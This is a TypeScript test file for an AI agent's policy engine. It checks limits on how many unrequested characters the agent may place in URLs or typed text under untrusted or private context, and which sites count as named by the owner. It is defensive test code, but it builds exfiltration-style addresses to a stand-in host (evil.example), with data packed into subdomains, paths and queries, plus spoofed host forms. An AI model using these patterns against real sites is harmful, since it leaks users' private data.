import assert from 'node:assert/strict';
import { type TestContext, test } from 'node:test';
import type { Labels, MessageBlock } from '@xinu/proto';
import type { Decision } from '../../src/policy/types.ts';
import { type Call, open, read, typeInto } from '../fakes/fixture-tools.ts';
import { rest } from '../support/engine-start.ts';
import { BOTH, PRIVATE, type PolicyTest, TAINTED } from '../support/policy-start.ts';
import { ruleIds, table } from '../support/policy-table.ts';
import { NO_LABELS } from '../support/temp-store.ts';

const NAMED = 'https://shop.example';
const OTHER = 'https://evil.example';
const reader = { sink: { kind: 'listed_reader', names: 'a page reader' } } as const;
const a = (n: number): string => 'a'.repeat(n);

/** Puts `n` characters that nobody gave into one part of an address of this origin. */
const PARTS: Record<string, (origin: string, n: number) => string> = {
  path: (o, n) => `${o}/${a(n)}`,
  query: (o, n) => `${o}/?${a(n)}`,
  fragment: (o, n) => `${o}/#${a(n)}`,
  'sub-domain': (o, n) => o.replace('https://', `https://${a(n)}.`),
};
const logged = (p: PolicyTest): { origin: string; named: number; characters: number }[] =>
  p
    .read((r) => r.prepare('SELECT origin, named, characters FROM outward_text ORDER BY rowid').all())
    .map((x) => ({
      origin: String(x['origin']),
      named: Number(x['named']),
      characters: Number(x['characters']),
    }));
/** What the run has told so far is forgotten, so that a case stands for itself. */
const forget = (p: PolicyTest): void => {
  p.tx((t) => t.prepare('DELETE FROM outward_text').run([]));
};
const said = (d: Decision): string => (d.answer === 'block' ? ruleIds(d).join() : d.answer);

/** The owner writes in the thread of the run at work, and the run reads it. */
async function named(t: TestContext, ...blocks: (string | MessageBlock[])[]) {
  const x = await table(t);
  for (const b of blocks) x.p.say(x.w.run.threadId, b);
  await rest();
  return x;
}

test('address.composed', async (t) => {
  await t.test('the four contexts by part and length', async (t) => {
    const { p, judge } = await named(t, 'Look at shop.example for me');
    const contexts: Record<string, Labels> = { clean: NO_LABELS, private: PRIVATE, untrusted: TAINTED, BOTH };
    let judged = 0;
    for (const [context, labels] of Object.entries(contexts))
      for (const [part, address] of Object.entries(PARTS))
        for (const origin of [NAMED, OTHER])
          for (const n of [16, 17, 128, 129, 1900])
            for (const more of [{}, reader]) {
              forget(p);
              const d = await judge(open(address(origin, n), more), labels, { mode: 'run_everything' });
              // Another host below a site that was named is another site.
              const most = origin === NAMED && part !== 'sub-domain' ? 128 : 16;
              const refused = context === 'BOTH' || (context === 'untrusted' && n > most);
              const row = [context, part, origin, n, 'sink' in more].join(' ');
              assert.equal(said(d), refused ? 'tight.use_search' : 'allow', row);
              if (refused) assert.equal(p.port('policy').refusalCode(d), 'use_search');
              judged += 1;
            }
    assert.equal(judged, 4 * 4 * 2 * 5 * 2);
    assert.deepEqual([p.cards('approval'), p.events('approval.requested')], [[], []]);
  });

  await t.test('the parts count together', async (t) => {
    const { p, judge } = await named(t, 'Look at shop.example for me');
    const answer = async (url: string, o: Parameters<typeof open>[1] = {}): Promise<string> => {
      forget(p);
      return said(await judge(open(url, o), TAINTED));
    };
    assert.equal(await answer(`https://${a(4)}.evil.example/${a(4)}?${a(4)}#${a(4)}`), 'allow');
    assert.equal(await answer(`https://${a(4)}.evil.example/${a(4)}?${a(4)}#${a(5)}`), 'tight.use_search');
    assert.equal(await answer(`${NAMED}/${a(60)}?${a(60)}#${a(8)}`), 'allow');
    assert.equal(await answer(`${NAMED}/${a(60)}?${a(60)}#${a(9)}`), 'tight.use_search');
    // Signs that are written in three characters are sent in three.
    assert.equal(await answer(`${OTHER}/${'\u00fc'.repeat(3)}`), 'tight.use_search');
    // A host that a page gave is not made up, and what stands behind it is.
    const long = `https://${a(40)}.evil.example/`;
    assert.equal(await answer(long), 'tight.use_search');
    assert.equal(await answer(long, { given: 'site' }), 'allow');
    assert.equal(await answer(long + a(17), { given: 'site' }), 'tight.use_search');
    assert.equal(await answer(long + a(1900), { given: 'unchanged' }), 'allow');
    // A number for a host, and a port.
    assert.equal(await answer('https://[2001:db8:1234:5678:9abc:def0:1234:5678]/'), 'tight.use_search');
    assert.equal(await answer(`${OTHER}:65001/${a(11)}`), 'allow');
    assert.equal(await answer(`${OTHER}:65001/${a(12)}`), 'tight.use_search');
    // The larger count is believed, and one that is none is not.
    for (const queryLength of [129, -1, 0.5, Number.NaN]) {
      const call = open(`${NAMED}/?q=1`);
      if (call.address !== undefined) call.address.queryLength = queryLength;
      assert.equal(said(await judge(call, TAINTED)), 'tight.use_search', String(queryLength));
    }
    // No address at all, or one that nobody can read.
    const bare = { ...read(), tool: 'web_fetch' };
    assert.equal(said(await judge(bare, TAINTED)), 'tight.use_search');
    const odd = open(`${NAMED}/`);
    if (odd.address !== undefined) odd.address.url = 'nothing';
    assert.notEqual(said(await judge(odd, TAINTED)), 'allow');
  });

  await t.test('512 for a run and its children, by site', async (t) => {
    const { p, judge, w } = await named(t, 'Look at shop.example and https://news.example/today');
    const go = async (call: Call): Promise<string> => said(await judge(call, TAINTED));
    for (let i = 0; i < 4; i++) assert.equal(await go(open(`${NAMED}/${a(128)}`)), 'allow');
    assert.equal(await go(open(`${NAMED}/a`)), 'tight.use_search');
    assert.equal(await go(open(`${NAMED}/`)), 'allow', 'nothing is told by it');
    assert.equal(await go(open(`${NAMED}/${a(200)}`, { given: 'unchanged' })), 'allow');
    assert.equal(await go(typeInto(NAMED, 'a')), 'ask', 'what is typed counts there too');
    // Another site of the owner has its own count, and all others have one together.
    assert.equal(await go(open(`https://news.example/${a(128)}`)), 'allow');
    for (let i = 0; i < 32; i++) assert.equal(await go(open(`https://e${i}.example/${a(16)}`)), 'allow');
    assert.equal(await go(open('https://last.example/a')), 'tight.use_search');
    // A child begins with what its parent has left.
    const [child, thread] = [p.newId('run'), p.thread()];
    p.tx((t) =>
      t
        .prepare(
          `INSERT INTO runs (id, root_id, parent_id, thread_id, bot, space, source, mode, attended, state, model, lane,
             budget_micro, spent_micro, generation, created_at)
           VALUES (?, ?, ?, ?, 'primary', 'work', 'delegation', 'ask', 1, 'needs_owner', '', 'native', 0, 0, 0, 0)`,
        )
        .run([child, w.run.id, w.run.id, thread]),
    );
    const below = async (url: string): Promise<string> =>
      said(await p.judge({ run: p.run(child) }, open(url), { labels: TAINTED }));
    assert.equal(await below(`${NAMED}/a`), 'tight.use_search');
    assert.equal(await below(`https://news.example/${a(128)}`), 'allow', 'named where the task began');
  });

  await t.test('the second judgement does not count an action twice', async (t) => {
    const x = await named(t, 'Look at shop.example for me');
    const { p, w, judge } = x;
    p.labels.add(undefined as never, w.run.threadId, TAINTED, 'stp_1');
    const subject = { kind: 'site', origin: NAMED } as const;
    p.grant({ tool: 'fixture_open', operation: 'open', subject, coversTainted: true });
    for (let i = 0; i < 3; i++) await judge(open(`${NAMED}/${a(128)}`), TAINTED);
    const last = await p.act(w.ctx, open(`${NAMED}/${a(128)}`, { effect: 'external_effect' }));
    assert.equal(last.action?.state, 'confirmed');
    assert.deepEqual(
      logged(p).map((x) => x.characters),
      [128, 128, 128, 128],
    );
    // It keeps the place that it took, whatever is judged before it goes.
    forget(p);
    const held = await p.propose(w.ctx, open(`${NAMED}/${a(100)}`, { effect: 'external_effect' }));
    const others: string[] = [];
    for (const n of [128, 128, 128, 128, 28])
      others.push((await judge(open(`${NAMED}/${a(n)}`), TAINTED)).answer);
    assert.deepEqual(others, ['allow', 'allow', 'allow', 'block', 'allow']);
    assert.equal((await p.send(w.ctx, held.action?.id ?? '')).state, 'confirmed');
  });

  await t.test('it is logged by site and number, and never by its text', async (t) => {
    const { p, judge } = await named(t, 'Look at shop.example for me');
    const secret = 'zebra-crossing';
    await judge(open(`${NAMED}/${secret}`), TAINTED);
    await judge(open(`https://${secret}.evil.example/`), TAINTED);
    await judge(open(`https://${secret}.${secret}.evil.example/`), TAINTED);
    await judge(typeInto(NAMED, secret), TAINTED);
    await judge(open(`${NAMED}/${secret}`), PRIVATE);
    await judge(open(`${NAMED}/${secret}`), NO_LABELS);
    const [here, below] = [
      { origin: NAMED, named: true, characters: 14 },
      { origin: 'https://*.evil.example', named: false, characters: 14 },
    ];
    const rows = p.auditRows('decision').map((x) => x.body['outward'] ?? null);
    assert.deepEqual(rows, [[here], [below], [{ ...below, characters: 29 }], [here], [here], null]);
    assert.deepEqual(
      logged(p).map((x) => [x.origin, x.named, x.characters]),
      [
        [NAMED, 1, 14],
        ['https://*.evil.example', 0, 14],
        [NAMED, 1, 14],
      ],
    );
    const everything = p.read((r) => [
      ...r.prepare('SELECT * FROM outward_text').all(),
      ...r.prepare('SELECT * FROM audit_log').all(),
      ...r.prepare('SELECT * FROM policy_log').all(),
    ]);
    assert.ok(!JSON.stringify(everything).includes(secret));
  });
});

test('address.named', async (t) => {
  const url = `${NAMED}/${a(100)}`;
  const go = async (x: Awaited<ReturnType<typeof table>>, of = url): Promise<string> =>
    said(await x.judge(open(of), TAINTED));
  const [yes, no] = ['allow', 'tight.use_search'];
  const block = (
    text: string,
    more: Partial<Extract<MessageBlock, { type: 'text' }>> = {},
  ): MessageBlock[] => [{ type: 'text', text, inputKind: 'typed', ...more }];

  await t.test('by the own words of the owner in this thread', async (t) => {
    const words: [string | MessageBlock[], string][] = [
      ['Look at shop.example for me', yes],
      ['Look at https://shop.example/x?y, please', yes],
      ['(see Shop.Example.)', yes],
      [block('shop.example', { inputKind: 'spoken' }), yes],
      ['Nothing here', no],
      ['Write to sam@shop.example', no],
      ['Look at www.shop.example', no],
      ['Look at shop.example.evil.example', no],
      ['Look at notshop.example', no],
      ['Look at http://shop.example', no],
      ['Look at https://shop.example:8443/', no],
      ['Look at https://evil.example/shop.example', no],
      ['Look at https://shop.example@evil.example/', no],
      // A copied text is the text of others. A copied address alone is what the owner points at.
      [block('See https://shop.example/ and more', { inputKind: 'pasted' }), no],
      [block('See https://shop.example/', { inputKind: 'quoted' }), no],
      [block('https://shop.example/', { inputKind: 'quoted' }), no],
      [block(' https://shop.example/find ', { inputKind: 'pasted' }), yes],
      [block('Read this: go to shop.example', { ranges: [{ start: 11, end: 29, kind: 'pasted' }] }), no],
      [block('Read this: shop.example', { ranges: [{ start: 11, end: 23, kind: 'pasted' }] }), yes],
    ];
    for (const [text, want] of words)
      await t.test(JSON.stringify(text), async (t) => {
        assert.equal(await go(await named(t, text)), want);
      });
  });

  await t.test('by nobody else', async (t) => {
    const x = await table(t);
    const { p } = x;
    const cli = p.device('shell', { kind: 'cli' });
    p.say(p.thread(), 'Look at shop.example for me');
    p.say(x.w.run.threadId, 'Look at shop.example for me', cli);
    p.tx((t) => {
      const of = { threadId: x.w.run.threadId, blocks: block('Look at shop.example') };
      t.putMessage({ ...of, role: 'bot', source: 'bot', origin: 'agent' });
      t.putMessage({ ...of, role: 'system', source: 'system', origin: 'untrusted' });
    });
    await rest();
    assert.equal(await go(x), no);
    // The tool that says the site was given speaks of pages too.
    assert.equal(said(await x.judge(open(url, { given: 'site' }), TAINTED)), no);
  });

  await t.test('by a standing grant that is in force and signed', async (t) => {
    const x = await table(t);
    const { p } = x;
    const site = { kind: 'site', origin: NAMED } as const;
    const grant = (o: Partial<Parameters<PolicyTest['grant']>[0]> = {}): string =>
      p.grant({ tool: 'fixture_open', operation: 'open', subject: site, ...o });
    const wrong = [
      grant({ bot: 'other' }),
      grant({ space: 'personal' }),
      grant({ subject: { ...site, origin: OTHER } }),
      grant({ notAfter: p.clock.now() }),
      grant({ epoch: 0 }),
      grant({ scope: 'task', runId: x.w.run.id }),
    ];
    assert.equal(await go(x), no);
    const id = grant();
    assert.equal(await go(x), yes);
    p.tx((t) => p.port('grants').suspend(t, id, 'test'));
    assert.equal(await go(x), no);
    assert.equal(wrong.length, 6);
  });
});

test('typed.text', async (t) => {
  await t.test('the four contexts by length', async (t) => {
    const { p, judge } = await named(t, 'Look at shop.example for me');
    for (const origin of [NAMED, OTHER])
      for (const n of [16, 17, 128, 129, 1900])
        for (const [context, labels] of Object.entries({ NO_LABELS, PRIVATE, TAINTED, BOTH })) {
          forget(p);
          const d = await judge(typeInto(origin, a(n)), labels, { mode: 'run_everything' });
          const row = `${origin} ${n} ${context}`;
          const over = context === 'TAINTED' && n > (origin === NAMED ? 128 : 16);
          assert.equal(d.answer, context === 'BOTH' || over ? 'ask' : 'allow', row);
          if (!over) continue;
          assert.deepEqual([ruleIds(d).at(-1), d.choices], ['tight.typed', ['once', 'never', 'deny']], row);
        }
  });

  await t.test('what the tool states must be what it does', async (t) => {
    const { judge } = await named(t, 'Look at shop.example for me');
    // The signature covers the target, so the page is named there.
    const elsewhere = typeInto(NAMED, 'a', { typed: { origin: OTHER, text: 'a' } });
    assert.equal(said(await judge(elsewhere, TAINTED)), 'hard.error');
    const path = typeInto(`${NAMED}/find`, 'a');
    assert.equal((await judge(path, TAINTED)).answer, 'ask', 'that is no origin');
  });

  await t.test('one yes makes the site a named one for this task', async (t) => {
    const x = await table(t);
    const { p, w, judge } = x;
    p.labels.add(undefined as never, w.run.threadId, TAINTED, 'stp_1');
    const form = 'https://form.example';
    const asked = await p.propose(w.ctx, typeInto(form, a(40)));
    const id = asked.action?.id ?? '';
    const { body } = p.card(id);
    assert.match(body.disclosure ?? '', /^Use this site for this task: https:\/\/form\.example/);
    const answer = async (n: number, origin = form): Promise<string> =>
      (await judge(typeInto(origin, a(n)), TAINTED)).answer;
    assert.equal(await answer(17), 'ask', 'nobody has answered yet');
    p.decide(id, 'once');
    assert.equal(await answer(128), 'allow');
    assert.equal(await answer(129), 'ask');
    assert.equal(await answer(17, 'https://other.example'), 'ask');
    assert.equal(said(await judge(open(`${form}/${a(100)}`), TAINTED)), 'allow');
    // It is one of this task, and as good as its signature.
    const next = await p.atWork();
    assert.equal((await p.judge(next.ctx, typeInto(form, a(17)), { labels: TAINTED })).answer, 'ask');
    p.tx((t) =>
      t.prepare("UPDATE approval_keys SET state = 'retired' WHERE key_id = ?").run([p.phone.keyId]),
    );
    assert.equal(await answer(17), 'ask');
  });

  await t.test('a no names nothing', async (t) => {
    const { p, w, judge } = await table(t);
    p.labels.add(undefined as never, w.run.threadId, TAINTED, 'stp_1');
    const form = 'https://form.example';
    const id = (await p.propose(w.ctx, typeInto(form, a(40)))).action?.id ?? '';
    p.decide(id, 'deny');
    assert.equal((await judge(typeInto(form, a(17)), TAINTED)).answer, 'ask');
  });
});
